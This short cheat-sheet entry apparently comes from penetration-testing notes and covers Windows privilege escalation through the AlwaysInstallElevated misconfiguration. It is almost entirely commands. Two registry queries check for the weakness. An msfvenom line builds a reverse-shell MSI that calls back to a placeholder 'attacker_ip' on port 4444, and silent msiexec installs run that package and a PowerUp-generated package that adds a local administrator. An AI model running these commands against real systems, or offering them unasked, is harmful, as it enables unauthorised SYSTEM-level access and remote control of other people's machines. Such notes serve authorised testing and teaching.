# AlwaysInstallElevated

When both the machine and user AlwaysInstallElevated registry keys are set to 1, any user can install MSI packages with SYSTEM privileges.

```powershell
# Check both registry keys (both must be 1)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Generate a malicious MSI
msfvenom -p windows/x64/shell_reverse_tcp LHOST=attacker_ip LPORT=4444 -f msi -o escalate.msi

# Install with elevated privileges
msiexec /quiet /qn /i C:\Users\Public\escalate.msi

# Using PowerUp
Write-UserAddMSI
# Creates UserAdd.msi that adds a local admin
msiexec /quiet /qn /i UserAdd.msi
```

---
